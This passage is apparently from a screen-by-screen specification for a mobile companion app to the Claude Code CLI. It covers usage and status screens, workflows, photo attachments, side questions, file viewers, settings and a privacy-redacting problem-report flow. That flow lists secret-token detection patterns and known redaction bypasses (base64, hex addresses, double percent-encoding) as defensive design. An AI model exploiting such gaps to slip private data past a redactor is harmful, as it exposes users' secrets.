- Brief §25 T1 (Account). The tokens used today on this computer (`Fam.format.tokens`, summed from the transcripts there).
  The plan session and weekly bars with their reset times are **hidden until proven** on a subscription machine (SPK-42: `/usage`
  on the tested install shows session cost only). **Refresh** re-reads it. No sign-in or account controls: a muted line says
  sign-in is managed by `claude` on the computer, with **Open Terminal**. The Command menu row's hint reads "1.3M tokens today".

**SC-97 · Status · Sh · M2 · proto-chat (b21)**
- Brief §25 T1 (Support). Read-only facts: Familiar version, `claude` version, model, computer name and host, connection state, MCP
  summary and the state of Familiar's hook on the computer. **Copy details** copies them as text.

**SC-98 · Workflow run · Picker-style popup modal · M2 · proto-chat (b09)**
- Brief §31 (owner 04:58: "utracode/workflow view juga harus ada"; decision #55). The label is **Workflows** (no product name).
  520 px wide (phone width − 32 px), one scroller, ‹ back when opened from SC-85.
- Entry: a workflow group in the transcript (›), a run row in SC-85's Workflows section, the Command menu row "Workflow runs".
- Header: the name, a one-line description and the status ("Running · 3m 40s · 412k tokens", "Done", "Failed", "Stopped").
- **Phases** as a vertical stepper: one row each (state icon, title, "3 of 4 agents done", elapsed); the current phase is expanded
  and shows its agents as one-line rows (status dot, label, current action or "Done", tokens, › to the agent drill-down of SC-85).
- **Result** when done: the run's returned summary in a mono / Markdown block, collapsible.
- Actions: **Stop workflow** (one confirmation "Stop workflow <name>?"; running agents become Stopped), **Open transcript** (the
  parent session at the call), **Copy result**.
- Seed: §F.10.

**SC-72 · Attach a photo or screenshot · Sh · M3 · proto-chat**
- Brief §16 L: opened from the composer's `+` menu (Attach photo). Stories: US-103. Choose from the simulated photo picker (3 fake images), no size limit (DEC-150): a 24 MiB photo is offered and uploads with a progress bar ("Uploading name · 37 %") and **Cancel**, "It is
  uploaded to Familiar's cache folder on your computer, never into the project folder, and its path is added to your message." **Attach**. (H-04, US-190, DEC-160) Choosing a photo puts the token `[Image #N]` at the caret (N counts in the draft from 1 and is not reused inside it, also after a removal)
  and shows a **chip** above the box: a 32 dp thumbnail, "[Image #N] name" and a 48 dp **x** ("Remove [Image #N]") that removes the chip and the token; deleting the token
  by hand drops the chip. A chip never exists without its token. There is no cap on the number or the size of images (DEC-150). On Send the tokens are renumbered 1.. in order of first appearance and **one trailing line per picture is appended, `@path` or `@"path with space"`**
  (the upload path, US-103.1); each chip becomes a tile of the sent bubble. A meta record `[Image: source: <path>]` (a picture pasted in the CLI terminal) is not
  drawn. A message taken mid-turn is recorded as `attachment` / `queued_command` by the CLI; its shape with pictures is **unverified** (IS-12).


**SC-99 · Side question · Picker-style popup modal · M2 · proto-chat**
- Owner feedback 2026-12-22 (OF2): "ask a quick question about the current session without adding it to the conversation". Behaviour follows only the
  public documentation of the CLI's `/btw` command (https://code.claude.com/docs/en/interactive-mode, "Side questions with /btw", read 2026-12-22):
  the question and answer are **not added to the conversation**; it **works while a turn runs and does not interrupt it**; it has **no tool access**
  (it answers from what the session already holds); the answer is **one response** (ask again for another); every exchange is kept in memory (no count cap, DEC-150: the former newest-20 limit was not a technical safeguard; never on disk) and
  the newest **5 earlier** ones show dimmed above the current answer with a "Show N older" button for the rest; the answer can be copied as raw Markdown; it can be
  dismissed at any time and reopened on the latest exchange. Not built (documented but out of scope): forking the answer into a background agent.
  Lib `chat-18` (`Fam.lib.chat.sideQuestion`: `parse, availability, ask, retry, list, clear, restore, answerFor`), source `js/screens/SC-99.js`. Store
  `ui.btw.<sessionId>` only; nothing is written to `transcripts.*`, the session row or the outbox. The prototype's answers are generated from the
  session's own transcript (last file, last command, tool counts as a table, a summary).
- Params: `sessionId`, `question?` (asked at once), `from?` ('SC-22' adds a back button). **Entry points**: composer **+ > Side question**; typing
  **`/btw <question>`** in the box and sending; Command menu > Session > **Side question** and "btw <question>" in its filter (SC-22).
- Layout: a centred popup modal (picker family, 520 px, max height 70 %); title row (icon, "Side question", muted `/btw`, **Clear side questions**
  icon button when exchanges exist); ONE scroller (earlier questions, the current question, its state); a **pinned question row** (36 dp text field
  "Ask about this session…" + **Ask**). Autofocus on the field only with a keyboard or pointer (as the pickers).
- States:
  | State | What shows |
  |---|---|
  | empty (nothing asked) | one muted sentence ("It is not added to the conversation, uses no tools and does not interrupt the agent.") and three example questions as one-line rows (Which file did you change last? · Summarise what you did so far · Which tools did you use?) |
  | asking | the question on an accent tint and the working line (three brand dots, "Answering…"); Ask is disabled; Esc dismisses, the answer arrives meanwhile (~1.5 s) |
  | answer | the Markdown answer (tables, code, paths), the note "From this conversation only. Not saved in it." and **Copy answer** (raw Markdown, snackbar "Answer copied") |
  | error | "Could not get an answer" + the cause + **Retry** (Retry recovers; disabled while offline); reached with the panel's Force state = error or when the connection is lost before the answer |
  | folder not trusted yet (DEC-193) | "Side questions need a trusted folder. Earlier answers stay readable." and **Open Terminal** (SC-13, the computer's own question); the typed question stays in the box, nothing starts (the question would run the CLI in the folder without its trust question, and with it the folder's hooks and MCP servers); once trusted the dialog is back. Trusted is what the CLI reported or the person answered there: adding, picking or listing a folder is not |
  | offline / read-only | the reason as one muted line ("Not connected to Studio desktop. Side questions run on the computer, so they need a connection."); the field is disabled ("Not available"); earlier answers stay readable; asking is refused with the reason |
- Limits: a question has no length limit (DEC-150; only an empty one is refused), one question at a time per session ("busy" otherwise). Question and answer text is
  Fam.text-safe; HTML and bidi controls are shown as text.
- Accessibility: the dialog is labelled "Side question"; "Answer ready" or "Could not get an answer" is announced politely once; Enter asks, Esc closes; earlier
  questions are buttons that show that exchange.
- Keyboard: initial focus the field (keyboard or pointer) else the dialog; Enter asks; Esc closes (never sends anything to the conversation).

**SC-102 · Decisions · Sheet (bottom sheet below 840 dp, centred modal from 840 dp) · M2 · frontend (owner request 2026-12-22, via familiar-vscode; DEC-153)**
- Purpose: everything the agent asked or decided in this session in one place, answered with one tap each. Source `js/screens/SC-102.js`, rows `js/lib/system-18.js`
  (`Fam.lib.system.digestUi.sheet`), core `system-17`. Params: `sessionId`, `anchor?`, `from?` ('SC-22' adds a back button). **Entry points**: the composer's
  decisions chip, a digest card's **Open all**, the Command menu row **Decisions** (also while the chip is hidden: the sheet then shows its empty state). It **opens
  only by a user action**, never by itself.
- Layout: title "Decisions" with Close (44 dp head, drag handle on a bottom sheet), summary line ("3 decisions waiting · 2 decided", zero waiting: "Nothing
  waiting · 2 decided"), one gate note when taps cannot send (§SC-15 Guards), then three sections with headings level 3: **Waiting for you (n)**, **Decided for you (n)**,
  **Earlier (n)** (collapsed; answered, undone and superseded rows; a seen decision stays under Decided). Newest first, the items of one reply in block order. Each row is the **same component as the card**
  (one component, two hosts). 50 rows per section, then **Show 50 more** (render cost only, nothing is dropped). Bottom sheet: at most 85 % of the window height, ONE scroller (the body).
  Expanded and large: centred modal, width min(520, window - 32). Book posture: in the right half; tabletop: in the lower half, 24 dp clear of the fold; never across a hinge.
- **Search** (US-208): a "Search decisions" field under the summary filters every row by its number or id, text, choice, reason (evidence) and answer,
  ignoring case and accents, every word; it says "n of total" or "No decisions match", opens Earlier while it searches, and the first Esc clears it.
- **Stable while open**: a row that arrives while the sheet is open is counted in the **"N new. Show"** bar (floating at the bottom edge, zero layout height) and inserted
  when the user taps it or reopens the sheet, so no row moves under the finger; a state change (an answer, Seen, a newer revision) happens **in place** and does not reorder.
- States: content · empty (title "No decisions yet", body "When the agent asks you something or decides for you, it appears here.", no card is drawn for `items: []`) ·
  card pending / offline / read-only (the gate note, `aria-disabled` buttons) · bypass (note, taps go to the box) · queued · stale ("This changed. Review it again.") ·
  unsafe option · answered / elsewhere / undone / superseded lines · seen (green check) · asked · no search result · not sent (Retry).
- After a send, focus moves to the **next waiting item's options**, never into the composer, and the sheet stays open; after a draft (long press, Undo, Something else…) the
  sheet closes and the focus is in the box. Initial focus: the first enabled option of the first waiting item (the sheet when empty). Esc, Back and the scrim close it and
  return the focus to the chip (or to the Command menu's opener). One polite live region "{n} decisions waiting" (debounced 1 s); "Not sent" is assertive.
- Copy and rules: §SC-15 Decision digest. Complexity: a redraw is O(rows shown); rows are rebuilt only when their signature changes (focus and scroll stay).
- Checks: DG-7 (stale), DG-9 (N new), DG-12 (Undo), DG-20 (presentation, Esc, focus).

### A.4 Files: explorer, previews and editors

File screens follow brief §23 R1: the app bar carries the file name, the view switch (at most two modes), an **Edit** icon
and ⋮. There is **no bottom dock**. The meta line (folder, detected type "Detected: CSV, 3 columns", size, modified time)
moves to ⋮ › **Details**. ⋮ also holds Copy path, Mention in chat (inserts `@path`), Save a copy / Save to phone (SC-79),
"Show original" (for pretty-printed structured files) and "View as…" (Text, Hex, and any family that applies). Viewer
chosen by content, never by extension alone (US-060; fake detection reads the `detect` field of §F.8).

**SC-29 · File browser (Explorer tree) · S · M1 · proto-files**
- Brief §18 N1 (03:45 screenshots of the VS Code Explorer), §23 R2 (sticky), §23 R4 (Material Icon Theme), §22 Q. Stories:
  US-059, US-125 (M2 list-detail), US-067 (symlink row), US-138 (M2 drag source).
- Content: **one tree** with inline expand/collapse (chevron, 12 px indent per level, guides optional). No drill-down pages, no
  breadcrumb, no folder title row. **Removed**: the Name / Modified / Size pills and the "Hidden files" / "Hide ignored"
  toggles. **Show everything**: folders first, then files, natural name order (VS Code default); dotfiles shown;
  git-ignored entries shown dimmed (`--fam-git-ignored`); protected files (`.env`, keys) keep the `lock` icon and never
  open (US-066).
- Rows: 32 dp, a 16 px icon and a 14 px name on one line with an ellipsis; no size or time on the row (they live in
  long-press / ⋮ › Details and in the preview). Icons come from `Fam.icons.file(name, {folder, open})`, the **actual SVGs of the Material Icon
  Theme** (MIT, `material-icon-theme` 5.41.0; owner feedback 2026-12-22: not look-alikes). The lookup is the theme's own: whole file name (lower case),
  then the longest extension (`a.test.ts` tries `test.ts`, then `ts`), then the default file icon; folders by lower-case name with the open
  variant when expanded (`src`, `docs`, `test(s)`, `node_modules`, `.git`, `.github`, `.vscode`, `config`, `assets`, ... 106 names), else the default
  folder. 288 SVGs are vendored (162 extensions, 73 file names, 106 folder names; `tools/gen-file-icons.js` copies them from the package; NOTICE.md
  1b). An icon with a light-theme variant draws both and CSS shows the one for the app theme (toml, jinja, ...). **Fallback**: an unknown name gets
  `file`, an unknown folder `folder`. **Not vendored on purpose**: icons of AI vendors and spark or star shapes (`folder-claude`, gemini, copilot,
  openai ...): such names fall back to the default. **State glyphs keep Material Symbols**: protected `lock`, unreadable `lock`, symlink
  `file-symlink-file`. **Same icon everywhere a file or folder appears**: Explorer, quick open (and its recent files), mention picker, changes list,
  system file picker, breadcrumbs (folder icons), archive contents, chat path chips, tool rows, diff heads, image chips, composer attachment chips.
  App UI icons stay Material Symbols. Symlinks show `file-symlink-file` + "→
  ../atlas-api/shared". Row tap opens the preview; long-press = file menu (Copy path, Mention in chat, Save to phone,
  Details).
- **Git decorations** (VS Code colour registry values, MIT; badge = a right-aligned 11 px letter in the same colour):
  | Status | Name colour | Badge | Light | Dark |
  |---|---|---|---|---|
  | Untracked | green | U | `#007100` | `#73C991` |
  | Added | green | A | `#587c0c` | `#81b88b` |
  | Modified | amber | M | `#895503` | `#E2C08D` |
  | Deleted | red, strikethrough | D | `#ad0707` | `#c74e39` |
  | Renamed | green | R | `#007100` | `#73C991` |
  | Conflict | red | C | `#ad0707` | `#e4676b` |
  | Ignored | grey | none | `#8E8E90` | `#8C8C8C` |
  A folder containing changes gets its name coloured by its worst child and a 6 px dot on the right.
- **Git info line**: one 32 dp line at the top of the Explorer, **pinned (sticky) above the tree** (§0.6, R2):
  `⎇ plan/v1*  ↑1 ↓0  · 6 changes ›`. `*` = dirty work tree; `↑` / `↓` = ahead / behind; tapping the count opens SC-62; tapping
  the branch opens a small read-only popover (branch, upstream, last commit subject + time). A folder that is not a repo shows
  nothing. The count equals the length of SC-62's list.
- **Sticky folders**: the open folder's row stays pinned while its children scroll, at most 3 levels (VS Code sticky scroll).
- Layout: C full screen; M full screen capped; E/L the tree in the support pane (or main) with the preview in main.
- States: std; empty "This folder is empty"; error "No permission to read this folder"; offline "Files need a connection"
  (no cache, previews of opened files stay cached per RD-08 with stamp).
- Keyboard: arrows, Enter, Backspace = collapse / up, Ctrl+P = SC-30.

**SC-30 · Quick open · Sh / popover · M2 (US-069) · proto-files**
- Brief §35 decision #65. A **picker** (`Fam.ui.picker`, §0.6): a centred popup modal at every size, filter field on top,
  one-line rows. Fuzzy search across the project (recent first; git-ignored entries are listed last and dimmed, there is no
  toggle, brief §18 N1). Result rows use the Material Icon Theme (brief §23 R4). Ctrl+P; arrows + Enter.

**SC-31 · File preview (router of viewers) · S · M1 (M2/M3 families tagged) · proto-files**
- Stories: US-026, US-060, US-061, US-062, US-065, US-066, US-068 (action), US-087, US-089, US-091, US-114 (M3),
  US-115 (M3), US-116 (M3).
- **View modes (brief §23 R1): two at most, in the app bar.** Structured files (JSON, YAML, TOML, XML): `Tree | Source`.
  Markdown, HTML, SVG: `Preview | Source`. CSV / TSV: `Table | Source`. Plain text, code, logs: no switch. **No "Pretty" and no
  "Side by side" anywhere**: pretty-printing is how Source shows a minified structured file, with the original bytes
  through ⋮ › "Show original". The switch is a compact 2-option segmented control (28 dp) in the app bar, or an icon toggle
  below 400 dp. **Edit** is an app-bar icon; Save a copy and Copy path are in ⋮; the meta line is in ⋮ › Details; there is
  no bottom dock. The code palette is `--fam-code-*` (§D.1).
- Viewers by family (from `rendering.md` §2): text/code (line numbers, `--fam-code-*` highlight, wrap toggle, find) · Markdown
  (Preview, Source; ```mermaid blocks are drawn, see **Mermaid blocks** below) · HTML (static render, scripts off,
  indicator "Scripts off"; no toggle to run scripts (DEC-13); network always off) · CSV/TSV (read-only
  table with frozen header, delimiter shown; **Edit** → SC-33) · JSON (Tree, or Source with validation result
  "Valid JSON" or "Line 12: unexpected ","") · XML (Tree or Source + validation) · YAML/TOML (Tree or highlighted Source) ·
  SVG (Preview via sandboxed image, Source) · raster image → SC-69 · HEIF/AVIF (rendered when the panel's fake
  "device supports HEIF" is on, else info "This phone cannot show HEIF images" + Save to phone) · ICO (info + hex,
  Later) · PDF (M3: page images 1/3 with page nav; M1/M2: info + Save to phone) · audio/video (M3: play/pause, seek,
  time; simulated, no real media) · Office (metadata only: "Spreadsheet (OOXML), 3 sheets") · archive → SC-70 ·
  notebook (M3: cells, outputs as text) · diff/patch (coloured hunks) · ANSI log (Later: colours; M1: escapes stripped)
  · SQLite (Later: table list) · font (Later: sample text) · unknown binary → SC-36.
- **Rendered Markdown of a file** (`files-08`): the file's text is untrusted and drawn in time linear in its length. A table row is cut to the header's
  width and padded only when at most 3 cells are missing; a table of more than 1,000,000 positions (rows x columns) shows its source. An address in
  `<…>` holds no "<". The file type is judged line by line.
- Special states: **large** (48 MiB log: "Showing the first 1 MiB of 48 MiB" + Load more, US-065); **slow** (preview
  read timeout 30 s → error "The computer did not answer within 30 s" + Retry, P-08); **protected** (`.env`, private
  keys, Claude credential files: "Protected file. Familiar does not open secrets or sign-in files." no content shown,
  US-066); **outside project** (opened from a chat link outside the project: read-only note); std states.
- Edit entry: the **Edit** app-bar icon for text-family files (M2) → SC-32; HTML → SC-63; CSV → SC-33. **Edit guard (brief §35
  decision #64, supersedes #54)**: while a session works in this project, Edit opens the editor at once and shows a toast "A
  session is working in this project and may change this file."; there is no blocking dialog, and the save-conflict flow (SC-35)
  still protects the file.
- Layout: C full screen; M same; E/L in main or the support pane; one view at a time (no side-by-side option). A fixed find
  bar (≤ 36 dp) is the only sub-bar; one content scroller.
- Keyboard: Ctrl+F find; Ctrl+wheel zoom (M2).

**SC-32 · Text editor · S · M2 · proto-files**
- Stories: US-083, US-084, US-086. Line numbers, light highlight, find and replace (Ctrl+F / Ctrl+H), undo/redo,
  soft-wrap toggle, dirty marker "•" in the title, **Save** (explicit; no autosave), EOL and encoding badge
  ("LF · UTF-8"). Read-only states (US-086): file over the edit cap ("Too large to edit here: 6.2 MiB; limit 256 KiB"),
  lossy decode ("Saving would change bytes this editor cannot show"), symlink outside project. Draft recovery banner
  after a simulated app kill: "Restore unsaved changes from 14:02?" **Restore** / **Discard**.
- Layout: C full screen; the same view switch as SC-31 applies to Markdown (`Preview | Source`, one view at a time, no
  side-by-side, brief §23 R1); code uses `--fam-code-*`; TT editor upper, IME lower.
- Keyboard: Ctrl+S, Ctrl+Z, Ctrl+Shift+Z, Ctrl+F, Ctrl+H; Esc leaves editing with SC-34 when dirty.

**SC-33 · CSV grid editor · S · M2 · proto-files**
- Brief §23 R1: view switch `Table | Source`. Stories: US-090 (and US-089 view). Grid with frozen header and row numbers, cell edit in place, delimiter/quote/EOL
  preserved and shown ("Comma · quoted · CRLF"), read-only above 10,000 rows with the reason. Save → same conflict
  guard. Arrow keys move cells; Enter edits; Esc cancels the cell edit; Tab next cell. Layout `wide: true`.

**SC-63 · HTML editor with preview · S · M2 · proto-files**
- Brief §23 R1: `Preview | Source` switch, one view at a time at every size (no side-by-side). Stories: US-088. Source editor
  + preview (scripts off); the preview refreshes 500 ms after typing stops.

**SC-34 · Unsaved changes · Sh (dialog) · M2 · proto-files**
- "Save changes to app.ts?" **Save**, **Discard**, **Keep editing** (initial focus). All sizes: dialog ≤ 400.

**SC-35 · Save conflict · Sh · M2 · proto-files**
- Stories: US-085. "app.ts changed on Studio desktop since you opened it (14:02 → 14:05, by a session)." Actions **Show
  differences** (diff: theirs vs yours, unified; side-by-side at E/L), **Overwrite**, **Reload (lose my changes)**,
  **Save as copy** (`app.ts.mine-20261221-1405`). Esc = keep editing. C bottom sheet; M dialog; E/L side sheet with the
  diff full height.

**SC-36 · Binary info and hex · S · M1 · proto-files**
- Stories: US-064. Metadata (size, magic bytes "7F 45 4C 46 = ELF executable", modified), hex view (offset · hex ·
  text columns; 8 bytes per row when narrow, 16 otherwise; never more than 16), **Save to phone**. Ctrl+F finds bytes or text. `wide: true`.

**SC-62 · Changes (session edits, git as a second source) · S · M2 · proto-files** (built, Q-1)
- **Source (Q-1, DEC-155, US-155, US-092):** the list, and the "+357 −77" pill of the session bar that opens it (US-155), count the session's **own Edit,
  MultiEdit and Write lines taken from the transcript**, per file, not git (the folder may not be a repository; this is the shared rule of familiar-vscode
  D-18). **When the folder is a git repository a second list "Git changes" shows the working-tree diff** (the list below), so the owner can compare;
  outside a repository only the session list shows and "Not a git repository" is not an error. The prototype shows both: "Session edits" first (sessions-15, a tap shows the diff of its calls), then "Git changes" when the folder is a repository. **The pill** is a text button "+1 −1" in the session app bar from 600 dp, left of the view toggles, named "1 line added, 1 line removed. Open changes"; below 600 dp the ⋮ row reads "Changes +1 −1"; no edits, no pill.
- Brief §18 N1. Entry: the Explorer git line (tap the count), session ⋮ › Changes. Stories: US-092. List of changed files with
  the same name colours and badge letters as the Explorer (U, M, A, D, R, C; the table in SC-29) and counts "+12 −3"; tap → diff
  using the VS Code diff colours of the same theme. It shows the same changes as the Explorer. States:
  "Not a git repository"; "git not found on Studio desktop"; "Binary file changed (12 KiB → 14 KiB)"; empty "No
  changes"; std. Read-only (no stage, commit or push).

**SC-69 · Image viewer · S · M1 (fit) / M3 (zoom to 8×) · proto-files**
- Stories: US-063, US-025 (chat images), US-117 (M3 zoom and pan). Fit to screen, pinch/Ctrl+wheel/+/- zoom up to 8×
  (P-16), pan, dimensions and format. Decodes at screen size (fake image is an inline SVG placeholder of the right
  aspect ratio).

**SC-70 · Archive contents · S · M2 · proto-files**
- Stories: US-070. Entry list (path, size, compressed size) for zip/tar/gz; "Encrypted entry" marker; no extraction.

**SC-71 · Follow symlink · Sh (dialog) · M1 · proto-files**
- Stories: US-067. "shared points outside this project: ~/work/atlas-api/shared. Open it?" **Cancel** (initial focus),
  **Open read-only**.

**SC-79 · Save to phone / open file (system picker, simulated) · Sys · M1 · proto-files**
- Stories: US-068, US-002 (open mode for ssh_config). A simulated Android document picker inside the frame ("Save to
  Downloads", file name field, **Save**). Marked visually as a system surface (`--fam-surface-2`, system font, no app
  bar actions).

### A.5 System: settings, lock, updates, notifications, global surfaces

**SC-39 · Settings · S · M1 · proto-system**
- Stories: US-078, US-055 (channels), US-057 (background policy), US-071 (lock), US-072, US-073 (update options),
  US-082, US-105 (M3 language), US-107 (M3 beta channel), US-109 (M3 one updater), parity settings (§C.3).
- Categories (L at E/L; one list with sub-pages at C/M): **Appearance** (theme System/Light/Dark; **Code theme** row, value = current theme, opens
  SC-101; text size note "Follows your phone's font size") · **Sessions** (sort, group by, archive after N days 0–365 with "0 = never",
  "Ask before moving a session that is running", "Notify when a session needs you", **"Answer buttons send at once"** (decision digest, default on; off: a tap puts the answer in the box and a long press sends it; DEC-152, US-182)) · **Background connection**
  (While sessions run + 10 min (default) · Always · Only while the app is open; each with battery note) ·
  **Notifications** (channels list as on Android: Needs you, Finished, Failed or stopped, Connection, Background
  connection, Updates; "Show details on the lock screen" off) · **Privacy and security** (App lock on/off + "Lock after
  1 min in background"; "Protect all screens" off by default (US-072.2; approval cards and secret fields are always protected, US-072.1); "Clear copied folder paths after
  60 s"; "Answer approvals and prompts in chat" (on, DEC-175); Approval history → SC-61; **Problem reports** switch, on, "Record problems on this
  phone so you can report them. Nothing leaves the phone unless you send it. Off deletes the record.", US-211) · **Report a problem** → SC-81 (hidden
  while off) · **Keyboard** ("Enter sends" on; shortcuts → SC-67) · **Updates** (current
  version 0.4.0, "Check now", "Ask before installing" off, channel Stable/Beta (M3), "What's new" → SC-40) · **Storage**
  ("Cached lists 1.2 MiB", "Preview cache 18.4 MiB", **Clear cached data** → SC-80) · **Language** (M3: English,
  Bahasa Indonesia; switching shows a sample of translated strings) · **About** → SC-65.
- Brief §22 Q, §23 R2, §11 G5. **Every settings row has a leading icon** (this includes the sub-pages, SC-65 and SC-80); the
  group headers are sticky inside one scroller; a 2-3 choice setting is an inline segmented row, a boolean a switch row.
  Entry: sidebar footer / row-1 Settings icon, ⋮ › Settings, `#/settings/...` (opens in main).
- Layout: C full screen; M capped; E/L categories + section in main (one scroller per pane). States: content (local); Updates
  section has loading/error for "Check now".

**SC-80 · Clear cached data · Sh (dialog) · M1 · proto-system**
- "Clear cached lists and previews? Your computers, keys and settings stay." **Cancel**, **Clear**. Stories: US-082.

**SC-65 · About, usage and diagnostics · S · M1 · proto-system**
- Stories: US-079, US-080, US-081, US-108 (M3 entry). Tabs: **About** (version, licence MIT, "Works with Claude Code.
  Familiar is an independent, unofficial app." disclaimer, "What it connects to: only the computers you add, and the
  update server releases.vibeskoding.com (example)", open-source licences list incl. codicons CC BY 4.0) · **Usage**
  (on-device numbers only: sessions opened 42, prompts sent 17, approvals 9, data used this week 38.2 MiB) ·
  **Diagnostics** (last 200 log lines, redacted: no prompt text, tool input or tokens; **Export** → SC-79 save; **Report
  a problem** → SC-81, hidden while "Problem reports" is off).

**SC-81 · Report a problem · Sh · M3 · proto-system (the record behind it is M1)**
- Stories: US-108, US-210, US-211, US-212, US-213. Format shared with Familiar for Visual Studio Code
  (`docs/report-format.md` there: catalogue, issue layout, redaction classes, fingerprint, link limit); the phone adds the rules below. Target:
  `github.com/vibeskoding/familiar-mobile/issues/new` (public). **Nothing is sent by the app**: the user submits a prefilled page with their own account.
- **Record (M1).** A closed catalogue of problem codes (`send.failed`, `send.unconfirmed`, `start.failed`, `transcript.failed`, `load.stuck`,
  `card.failed`, `sq.failed`, `diagram.failed`, `connect.lost`, `connect.hostKey`, `tap.noEffect`, `app.crash`), states (working, waiting), error
  codes (timeout, refused, offline, closed, auth, notFound) and actions. The recorder accepts these values only: **no string of a chat, path, file,
  session or computer can reach the record**. One entry per code, state and error with a count; a repeat within 60 s is not counted; 40 entries and
  7 days (technical bound of a log that fills by itself). The prototype records a failed send (IS-26), a card that could not be sent, a failed start,
  a transcript that cannot be read and a lost connection; the rest of the catalogue has no trigger in the prototype.
- **Entry** (all gone when the setting is off): Settings category **Report a problem**; SC-65 › Diagnostics **Report a problem**; Command menu ›
  Support; a **Report** button on an error row (message not sent, card not sent, start failed, transcript error), which opens the sheet with that
  problem selected. No popup, toast or prompt announces a recorded problem, and the session ⋮ gets no entry.
- **Content, in reading and focus order:** "Issues are public. Anyone can read what you submit." and "Nothing is sent from the app. You review and
  submit on GitHub with your own account." · **Problem** radio list, newest first (cause → effect, local time, count), latest selected, plus
  "None of these" (then a **Feature** list) · **What happened? (optional)**, never cut · **Preview** (title, body as it will be sent, every hidden
  value a bordered chip such as `[host]`, a summary "7 items hidden: 3 paths, 2 hosts, …"; **Text to hide** + **Hide** for what a rule missed,
  filled from a selection in the preview; the original value is never offered back in the preview) · **Attachments** · **I checked the preview and
  the images** · footer **Copy report**, **Open issue page**. **Open issue page** stays disabled until the box is ticked; any change of title, body
  or attachments clears the tick.
- **Attachments.** `familiar-diagnostics.md` (environment table and the recorded codes) with **Save a copy**; **Add a screenshot** (system picker):
  every picture goes through the **blackout editor** (drag a box; keyboard: Enter adds, arrows move, Shift+arrows resize, Delete removes; Undo),
  is re-encoded as PNG (metadata and location dropped), the boxes painted into the pixels, listed as `screenshot-<n>.png` "Check before attaching"
  with **Black out**, **Save a copy**, **Remove**. "Screenshots are not hidden automatically. Black out anything private." With "Protect all screens"
  on, a note says screenshots of Familiar are blocked and links to the setting. Cancel attaches nothing; a file that is not a picture shows an error.
- **Link and limit.** `template=bug_report.yml`, `title`, `feature` and one parameter per section. Up to 6,000 characters of address; a longer report
  is not cut: the whole body goes on the clipboard and the link carries title, feature, summary and a request to paste it (**Save report** gives the
  same text as a file). After opening, the form gives way to a checklist (attach the files, review, submit) with **Save diagnostics again**, **Save a copy** per picture and **Close**; "Text you add on the GitHub page is not hidden automatically." The typed note and hidden texts are never stored: they live in memory until the page opens, the app resets or the setting goes off.
- **Title and fingerprint:** `[<feature>] <cause> → <effect>`; nothing recorded: "Reported by the user → No failure was recorded".
  Summary begins with `<!-- familiar-report v=1 feature=<id> code=<code> -->`.
- **Redaction** (runs on every change, also on typed text; 150 ms debounce). As the shared pass does, the rules run over several forms of the text
  and what any of them takes out is taken out, so a normalisation can only add redaction. **Forms:** the text as it is; its matching form with
  terminal sequences, controls and invisible characters each removed or made a space, in every combination of the kinds the text holds; every rule also tried at each place
  where something was removed; and, when it hides a word the others show, the percent-decoded text. Matching form: NFKC per character (a look-alike keeps its own character when NFKC would add a space), and Cyrillic or
  Greek look-alikes folded in a word that also holds Latin letters. Bidi marks never stay in the result. With nothing to hide the text keeps its own
  characters (emoji joiners, typography). In each form, in this order:
  1. **Secrets:** the shared pass of familiar-vscode, vendored unchanged (`vendor/familiar-vscode/report-rules.js`), with the phone's patterns as
     its extra class, after the shared secret rules (the split tokens of other kinds and the MD5 form run by themselves): `ssh`/`scp` targets · key fingerprints (SHA256 over several lines, MD5), public keys · tokens
     of other kinds split by a space or a line (`github_pat_`, `glpat-`, `hf_`, `tskey-` and the like; the shared rules join `ghp_`, `sk-ant-` and
     JSON web tokens) · "pw is", "sandi saya", "passwordku" · push tokens and endpoints (FCM, UnifiedPush, ntfy) · pairing codes (labelled, in
     letters, or 8 digits that are not a date), nonces, lease ids, key aliases · `content://` and `file://` addresses, quoted paths with spaces,
     `~user`.
  2. **What the user chose to hide and what this phone knows**, read by themselves in the text as typed and in every form, with the dots of
     version numbers in place (so neither can break a word a secret rule needs, and a host written like a version is still hidden): a pasted or retyped piece of chat
     (a whole line of 24 characters or more, or any 5 words in a row, also reflowed) from the transcripts, cards and agents, read recursively up to
     4,000,000 characters, newest first (memory bound) → `[chat text]` · computer labels, hosts, user names, project names and paths, session titles
     and two long words in a row of a title, device name; any spaces, line breaks, `_` or `-` between the parts count; a name of one or two
     characters only where it is used as a name (`as ci`, `ci@`); a plain-word folder name is not one. Names are read at every place where noise was
     removed, too, and a known IPv4 address is hidden wherever no octet is cut through: with a letter beside it (`version10.20.30.40`, `v10.20.30.40x`) or a
     dotted port or prefix (`10.20.30.40.22`).
  3. **What is left:** `user@host`, private host names (`.local`, `.lan`, `.internal`, `.corp`, `.home.arpa`, `.ts.net`), names with a port, dotted
     quads with leading zeros, dotted MAC addresses, absolute paths of two parts or more, key file names.
  The environment table gets the same pass with the known names. Versions of three parts (`v1.2.3`) and error or exit codes stay;
  four dotted numbers are an address, also written like a version (the shared rules at familiar-vscode `64ea5c9b`). Every rule is bounded and the known names are found all at once: the pass is linear (200,000 hostile characters took at most about 1.3 s on the development machine, also with 4,000 known names; a second form is built only for noise the text holds).
  Percent-encoded control bytes are noise (`%00` inside a name, also beside a percent run that cannot be decoded), percent-decoded text is read in every noise form, and an address after a word and a dot
  (`ver.10.0.0.1`) is hidden; `3.1.4.1.5` reads `[ip].5`, as in the shared rules (a dot port).
  Known limits, why the preview and the tick exist: prose, a name the phone does not know, a host on a public domain with no port, relative paths,
  a word written wholly in look-alike letters, fewer than 5 words of a chat line, everything inside a picture.
- **Accepted residuals of the security review (2026-12-23): needs the owner's acceptance before release.** Not hidden: a host or other value
  encoded in base64 · an IPv4 address written in hex (`0x64580C07`) · a known name written without its accents ("Reunion" for "Réunion") ·
  text percent-encoded twice (`%2520`) · a secret after a tab inside its name (`pass<TAB>word=`).
- **States:** nothing recorded ("No problem recorded yet. You can still describe one.") · recorded · preview open · long report · offline (notice,
  **Save report** primary) · opening (button "Opening…") · no browser ("No browser found. Copy the link instead." + **Copy link**) · after open ·
  copy failed (notice, **Save report**) · unreadable picture · setting off (no sheet).
- **Off** (Settings › Privacy and security › **Problem reports**, default on): the record and the draft are deleted, nothing is recorded, every entry
  is hidden. The technical log of SC-65 (Export) is separate and stays.
- **Layout:** bottom sheet at C, dialog at M; two panes (form, preview) from 840 dp when flat; in a folded posture one column inside one screen half.
  One scroller (the sheet body). The draft survives close, resize and fold.

**SC-101 · Code theme · Sh · M1 · frontend (owner feedback 2026-12-22; SC-99 is proto-chat's side question)**
